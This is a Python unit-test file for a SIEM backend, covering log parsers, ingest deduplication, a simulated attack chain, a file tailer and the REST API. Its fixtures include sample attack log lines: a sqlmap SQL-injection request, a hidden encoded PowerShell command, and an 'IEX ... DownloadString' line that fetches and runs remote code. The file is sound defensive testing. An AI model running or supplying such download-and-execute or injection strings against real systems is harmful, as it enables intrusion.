"""End-to-end checks: parsers, ingest dedupe, simulator seed, and the HTTP API.

Run from the backend folder:
    python -m unittest discover -s tests -v
Uses a temporary database, so the real backend/siem.db is never touched.
"""
import json
import os
import sys
import tempfile
import unittest
from datetime import datetime, timedelta, timezone
from pathlib import Path

BACKEND = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(BACKEND))

TMP_DIR = tempfile.mkdtemp(prefix="siem-test-")
os.environ["SIEM_DB"] = str(Path(TMP_DIR) / "test.db")
os.environ["SIEM_SEED"] = "0"  # the tests seed explicitly

import db  # noqa: E402
import simulator  # noqa: E402
from normalize import (ParseError, is_external, parse_linux_auth,  # noqa: E402
                       parse_web, parse_windows)
from ingest import ingest_lines  # noqa: E402

ATTACKER = "203.0.113.66"


class ParserTests(unittest.TestCase):
    def test_web_request_fields(self):
        line = ('203.0.113.66 - - [14/Dec/2026:10:00:00 +0000] "GET /search?q=%27%20OR%201%3D1-- '
                'HTTP/1.1" 500 210 "-" "sqlmap/1.8.3#stable"')
        ev = parse_web(line)
        self.assertEqual(ev["event_type"], "http_request")
        self.assertEqual(ev["severity"], "high")
        self.assertEqual(ev["extra"]["http_status"], 500)
        self.assertEqual(ev["extra"]["user_agent"], "sqlmap/1.8.3#stable")
        self.assertIn("' OR 1=1", ev["extra"]["url_decoded"])
        self.assertEqual(ev["is_external_ip"], 1)
        self.assertEqual(ev["timestamp"], "2026-12-14T10:00:00Z")

    def test_web_bad_line(self):
        with self.assertRaises(ParseError):
            parse_web("this is not a log line")

    def test_linux_invalid_user_and_success(self):
        ev = parse_linux_auth("Dec 14 10:00:00 web01 sshd[1234]: Invalid user admin from "
                              "203.0.113.66 port 5000", year=2026)
        self.assertEqual(ev["event_type"], "invalid_user")
        self.assertEqual(ev["username"], "admin")
        ev = parse_linux_auth("Dec 14 10:00:00 web01 sshd[1234]: Accepted password for "
                              "j.smith from 10.0.0.12 port 5000 ssh2", year=2026)
        self.assertEqual(ev["event_type"], "auth_success")
        self.assertEqual(ev["is_external_ip"], 0)

    def test_windows_process_and_service(self):
        ev = parse_windows(json.dumps({
            "EventID": 4688, "TimeCreated": "2026-12-14T10:00:00Z", "Computer": "WS-FIN-07",
            "SubjectUserName": "svc_helpdesk",
            "ProcessName": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "CommandLine": "powershell.exe -nop -w hidden -enc AAAA"}))
        self.assertEqual(ev["event_type"], "process_created")
        self.assertEqual(ev["username"], "svc_helpdesk")
        ev = parse_windows(json.dumps({
            "EventID": 7045, "TimeCreated": "2026-12-14T10:05:00Z", "Computer": "WS-FIN-07",
            "ServiceName": "UpdaterSvc", "ImagePath": r"C:\Users\Public\updater.exe -s"}))
        self.assertEqual(ev["event_type"], "service_installed")
        self.assertEqual(ev["extra"]["service_name"], "UpdaterSvc")
        self.assertIn(r"\Users\Public", ev["command_line"])

    def test_windows_group_add_uses_member(self):
        ev = parse_windows(json.dumps({
            "EventID": 4732, "TimeCreated": "2026-12-14T10:00:00Z", "Computer": "WS-FIN-07",
            "TargetUserName": "Administrators", "MemberName": "svc_helpdesk",
            "GroupName": "Administrators", "SubjectUserName": "j.smith"}))
        self.assertEqual(ev["event_type"], "group_member_added")
        self.assertEqual(ev["username"], "svc_helpdesk")
        self.assertEqual(ev["extra"]["group"], "Administrators")
        self.assertEqual(ev["extra"]["actor"], "j.smith")

    def test_internal_ranges(self):
        self.assertEqual(is_external("10.0.0.12"), 0)
        self.assertEqual(is_external("192.168.1.40"), 0)
        self.assertEqual(is_external("127.0.0.1"), 0)
        # 203.0.113.0/24 is a documentation range, not private: it must count as external.
        self.assertEqual(is_external("203.0.113.66"), 1)
        self.assertEqual(is_external("198.51.100.23"), 1)


class PipelineTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        db.init_db()
        cls.seed_result = simulator.seed(force=True)

    def test_seed_loaded_events(self):
        self.assertTrue(self.seed_result["seeded"])
        self.assertGreater(db.count_events(), 300)

    def test_attack_chain_is_present(self):
        conn = db.connect()
        try:
            def count(sql, params=()):
                return conn.execute(sql, params).fetchone()[0]
            self.assertGreaterEqual(count(
                "SELECT COUNT(*) FROM events WHERE event_type='auth_failure' AND source_ip=?",
                (ATTACKER,)), 5)
            self.assertGreaterEqual(count(
                "SELECT COUNT(*) FROM events WHERE event_type='auth_success' AND source_ip=?",
                (ATTACKER,)), 2)
            self.assertGreaterEqual(count(
                "SELECT COUNT(*) FROM events WHERE event_type='log_cleared'"), 1)
            self.assertGreaterEqual(count(
                "SELECT COUNT(*) FROM events WHERE event_type='service_installed'"), 1)
            self.assertGreaterEqual(count(
                "SELECT COUNT(*) FROM events WHERE event_type='group_member_added' "
                "AND extra LIKE '%Administrators%'"), 1)
            self.assertGreaterEqual(count(
                "SELECT COUNT(*) FROM events WHERE event_type='http_request' AND source_ip=? "
                "AND extra LIKE '%sqlmap%'", (ATTACKER,)), 1)
        finally:
            conn.close()

    def test_ingest_deduplicates(self):
        line = ('10.0.0.12 - - [14/Dec/2026:09:00:00 +0000] "GET / HTTP/1.1" 200 512 "-" '
                '"Mozilla/5.0"')
        first = ingest_lines("web", [line], run_detect=False)
        second = ingest_lines("web", [line], run_detect=False)
        self.assertEqual(first["accepted"], 1)
        self.assertEqual(second["accepted"], 0)
        self.assertEqual(second["duplicates"], 1)

    def test_ingest_reports_bad_lines(self):
        result = ingest_lines("windows", ["not json"], run_detect=False)
        self.assertEqual(result["accepted"], 0)
        self.assertEqual(len(result["errors"]), 1)


class ApiTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        from fastapi.testclient import TestClient
        import main
        db.init_db()
        if db.count_events() == 0:
            simulator.seed()
        cls.client = TestClient(main.app)

    def test_status(self):
        r = self.client.get("/api/status")
        self.assertEqual(r.status_code, 200)
        self.assertGreater(r.json()["events"], 300)

    def test_overview_shape(self):
        r = self.client.get("/api/overview")
        self.assertEqual(r.status_code, 200)
        body = r.json()
        for key in ("kpis", "timeline_24h", "severity_24h", "log_sources_24h",
                    "latest_alerts", "top_suspicious_ips", "mitre_grid"):
            self.assertIn(key, body)
        self.assertEqual(len(body["timeline_24h"]), 24)
        self.assertGreater(body["kpis"]["events_24h"], 0)
        for key in ("events_stored", "high_open", "log_sources"):
            self.assertIn(key, body["kpis"])
        self.assertGreater(body["kpis"]["events_stored"], 300)
        self.assertIn("open_alerts_by_severity", body)
        self.assertIn("last_event_at", body)
        for hour in body["timeline_24h"]:
            self.assertIn("all", hour)
            self.assertIn("failed_or_errors", hour)
            self.assertLessEqual(hour["failed_or_errors"], hour["all"])
        for ip in body["top_suspicious_ips"]:
            self.assertEqual(set(ip), {"ip", "is_external", "alerts", "worst_severity"})
        for item in body["mitre_grid"]:
            self.assertIn("name", item)
            self.assertIn("worst_severity", item)

    def test_event_search_fields(self):
        r = self.client.get("/api/events", params={"q": f"ip:{ATTACKER}", "limit": 500})
        self.assertEqual(r.status_code, 200)
        items = r.json()["items"]
        self.assertGreater(len(items), 0)
        self.assertTrue(all(i["source_ip"] == ATTACKER for i in items))
        r = self.client.get("/api/events", params={"q": "type:log_cleared"})
        self.assertGreaterEqual(r.json()["total"], 1)
        r = self.client.get("/api/events", params={"q": "source:web sqlmap"})
        self.assertGreaterEqual(r.json()["total"], 1)

    def test_event_detail_and_missing(self):
        first = self.client.get("/api/events", params={"limit": 1}).json()["items"][0]
        self.assertEqual(self.client.get(f"/api/events/{first['id']}").status_code, 200)
        self.assertEqual(self.client.get("/api/events/999999999").status_code, 404)

    def test_rules_listing_and_toggle(self):
        r = self.client.get("/api/rules")
        self.assertEqual(r.status_code, 200)
        rules = r.json()["items"]
        self.assertEqual(len(rules), 11)
        for rule in rules:
            self.assertIn("logic_summary", rule)
            self.assertIn("mitre_id", rule)
        rule_id = rules[0]["id"]
        r = self.client.patch(f"/api/rules/{rule_id}", json={"enabled": False})
        self.assertFalse(r.json()["enabled"])
        r = self.client.patch(f"/api/rules/{rule_id}", json={"enabled": True})
        self.assertTrue(r.json()["enabled"])
        self.assertEqual(self.client.patch("/api/rules/LH-999",
                                           json={"enabled": True}).status_code, 404)

    def test_alert_workflow(self):
        db.upsert_alert({
            "rule_id": "LH-TEST", "rule_title": "Test alert", "severity": "high",
            "mitre_id": "T1110.001", "status": "open", "source_ip": ATTACKER,
            "username": "j.smith", "hostname": "web01", "first_seen": "2026-12-14T10:00:00Z",
            "last_seen": "2026-12-14T10:05:00Z", "event_count": 1, "summary": "test",
            "event_ids": [1], "dedupe_key": "test-workflow-key"})
        target = db.get_alert_by_dedupe_key("test-workflow-key")
        detail = self.client.get(f"/api/alerts/{target['id']}").json()
        self.assertEqual(detail["rule_id"], "LH-TEST")
        self.assertEqual(detail["mitre_url"], "https://attack.mitre.org/techniques/T1110/001/")
        r = self.client.patch(f"/api/alerts/{target['id']}", json={"status": "investigating"})
        self.assertEqual(r.json()["status"], "investigating")
        self.assertEqual(self.client.patch(f"/api/alerts/{target['id']}",
                                           json={"status": "bogus"}).status_code, 422)
        self.assertEqual(self.client.get("/api/alerts/999999999").status_code, 404)

    def test_ingest_endpoint(self):
        line = ('10.0.0.99 - - [14/Dec/2026:08:00:00 +0000] "GET /new HTTP/1.1" 200 10 "-" "x"')
        r = self.client.post("/api/ingest", json={"source_type": "web", "lines": [line]})
        self.assertEqual(r.status_code, 200)
        self.assertEqual(r.json()["accepted"], 1)
        r = self.client.post("/api/ingest", json={"source_type": "nope", "lines": []})
        self.assertEqual(r.status_code, 422)

    def test_simulator_stream_toggle(self):
        r = self.client.post("/api/simulator/stream", json={"enabled": True})
        self.assertEqual(r.status_code, 200)
        self.client.post("/api/simulator/stream", json={"enabled": False})

    def test_simulator_start_stop_endpoints(self):
        r = self.client.post("/api/simulator/start")
        self.assertEqual(r.status_code, 200)
        self.assertTrue(r.json()["streaming"])
        self.assertTrue(self.client.get("/api/simulator/status").json()["streaming"])
        r = self.client.post("/api/simulator/stop")
        self.assertFalse(r.json()["streaming"])
        self.assertFalse(self.client.get("/api/simulator/status").json()["streaming"])

    def test_free_text_search_uses_fts(self):
        ingest_lines("linux_auth", [
            "Dec 14 10:00:00 web01 sshd[99]: Failed password for zqprobe42 from "
            "10.0.0.7 port 4000 ssh2"], run_detect=False)
        r = self.client.get("/api/events", params={"q": "zqprobe42"})
        self.assertEqual(r.status_code, 200)
        self.assertGreaterEqual(r.json()["total"], 1)
        r = self.client.get("/api/events", params={"q": "zqprobe42 nonexistentword99"})
        self.assertEqual(r.json()["total"], 0)


class XmlAndTailerTests(unittest.TestCase):
    XML_4625 = (
        "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'>"
        "<System><EventID>4625</EventID>"
        "<TimeCreated SystemTime='2026-12-14T10:00:00.1234567Z'/>"
        "<Computer>DC01</Computer></System>"
        "<EventData><Data Name='TargetUserName'>admin</Data>"
        "<Data Name='IpAddress'>203.0.113.66</Data></EventData></Event>")

    def test_windows_xml_event_parses(self):
        ev = parse_windows(self.XML_4625)
        self.assertEqual(ev["event_type"], "auth_failure")
        self.assertEqual(ev["hostname"], "DC01")
        # Canonical timestamps are whole seconds, same as every other source.
        self.assertEqual(ev["timestamp"], "2026-12-14T10:00:00Z")

    def test_tailer_reads_only_supported_files_and_resumes(self):
        import tailer
        root = Path(tempfile.mkdtemp(prefix="siem-inbox-"))
        tailer.ensure_inbox(root)
        web = root / "web" / "access.log"
        line1 = '10.0.0.5 - - [14/Dec/2026:07:00:00 +0000] "GET /a HTTP/1.1" 200 1 "-" "t"'
        line2 = '10.0.0.5 - - [14/Dec/2026:07:00:01 +0000] "GET /b HTTP/1.1" 200 1 "-" "t"'
        web.write_text(line1 + "\n" + line2[:20], encoding="utf-8")  # second line incomplete
        (root / "web" / "notes.txt").write_text(line2 + "\n", encoding="utf-8")  # wrong suffix
        t = tailer.Tailer(root=root, interval=0.1)
        self.assertEqual(t.poll_once(), 1)
        with web.open("a", encoding="utf-8") as fh:
            fh.write(line2[20:] + "\n")
        self.assertEqual(t.poll_once(), 1)
        self.assertEqual(t.poll_once(), 0)  # nothing new, no re-ingest

    def test_tailer_handles_truncation(self):
        import tailer
        root = Path(tempfile.mkdtemp(prefix="siem-inbox-"))
        tailer.ensure_inbox(root)
        path = root / "windows" / "events.jsonl"
        rec = json.dumps({"EventID": 4720, "TimeCreated": "2026-12-14T11:00:00Z",
                          "Computer": "WS-HR-02", "TargetUserName": "tailer_user_a",
                          "SubjectUserName": "j.smith"})
        path.write_text(rec + "\n", encoding="utf-8")
        t = tailer.Tailer(root=root, interval=0.1)
        self.assertEqual(t.poll_once(), 1)
        # Truncate and rewrite with a shorter record: the tailer must start over from byte 0.
        short = json.dumps({"EventID": 4720, "TimeCreated": "2026-12-14T11:00:00Z",
                            "Computer": "WS-HR-02", "TargetUserName": "u2"})
        path.write_text(short + "\n", encoding="utf-8")
        self.assertLess(len(short), len(rec))
        self.assertEqual(t.poll_once(), 1)


class AttackAnchorTests(unittest.TestCase):
    def test_anchor_is_0140_local_within_24h(self):
        now = datetime.now(timezone.utc)
        anchor = simulator.attack_anchor(now)
        self.assertLessEqual(anchor, now)
        self.assertGreater(anchor, now - timedelta(hours=24))
        local = anchor.astimezone()
        self.assertEqual((local.hour, local.minute), (1, 40))


class RexContractTests(unittest.TestCase):
    """Fields and mappings Rex's detection engine and frontend depend on."""

    @classmethod
    def setUpClass(cls):
        from fastapi.testclient import TestClient
        import main
        db.init_db()
        if db.count_events() == 0:
            simulator.seed()
        cls.client = TestClient(main.app)

    def test_powershell_and_group_mappings(self):
        ps = parse_windows(json.dumps({
            "EventID": 4104, "TimeCreated": "2026-12-14T10:00:00Z", "Computer": "WS-FIN-07",
            "ScriptBlockText": "IEX (New-Object Net.WebClient).DownloadString('http://x/a.ps1')"}))
        self.assertEqual(ps["event_type"], "powershell_script")
        self.assertIn("DownloadString", ps["command_line"])
        for code in (4728, 4756):
            ev = parse_windows(json.dumps({
                "EventID": code, "TimeCreated": "2026-12-14T10:00:00Z", "Computer": "DC01",
                "TargetUserName": "Admins", "MemberName": "svc_helpdesk",
                "GroupName": "Admins", "SubjectUserName": "j.smith"}))
            self.assertEqual(ev["event_type"], "group_member_added")
            self.assertEqual(ev["username"], "svc_helpdesk")

    def test_alert_detail_has_rule_text_and_mitre_url(self):
        db.upsert_alert({
            "rule_id": "LH-001", "rule_title": "Brute-force login attempt",
            "severity": "high", "mitre_id": "T1110.001", "mitre_name": "Brute Force",
            "description": "14 failed logins for 'deploy' on web01 from 203.0.113.66",
            "status": "open", "source_ip": ATTACKER, "username": "deploy",
            "hostname": "web01", "first_seen": "2026-12-14T10:00:00Z",
            "last_seen": "2026-12-14T10:05:00Z", "event_count": 14, "summary": "test",
            "event_ids": [], "dedupe_key": "contract-detail-key"})
        target = db.get_alert_by_dedupe_key("contract-detail-key")
        body = self.client.get(f"/api/alerts/{target['id']}").json()
        self.assertEqual(body["description"],
                         "14 failed logins for 'deploy' on web01 from 203.0.113.66")
        self.assertEqual(body["mitre_name"], "Brute Force")
        self.assertEqual(body["mitre_url"], "https://attack.mitre.org/techniques/T1110/001/")
        self.assertTrue(body["logic_summary"])
        self.assertTrue(body["rule_description"])

    def test_events_return_extra_object_and_raw_log(self):
        items = self.client.get("/api/events", params={"q": f"ip:{ATTACKER}",
                                                      "limit": 5}).json()["items"]
        self.assertGreater(len(items), 0)
        for item in items:
            self.assertIsInstance(item["extra"], dict)
            self.assertIn("raw_log", item)

    def test_alert_columns_exist(self):
        conn = db.connect()
        try:
            names = {r["name"] for r in conn.execute("PRAGMA table_info(alerts)")}
        finally:
            conn.close()
        self.assertIn("mitre_name", names)
        self.assertIn("description", names)


if __name__ == "__main__":
    unittest.main()
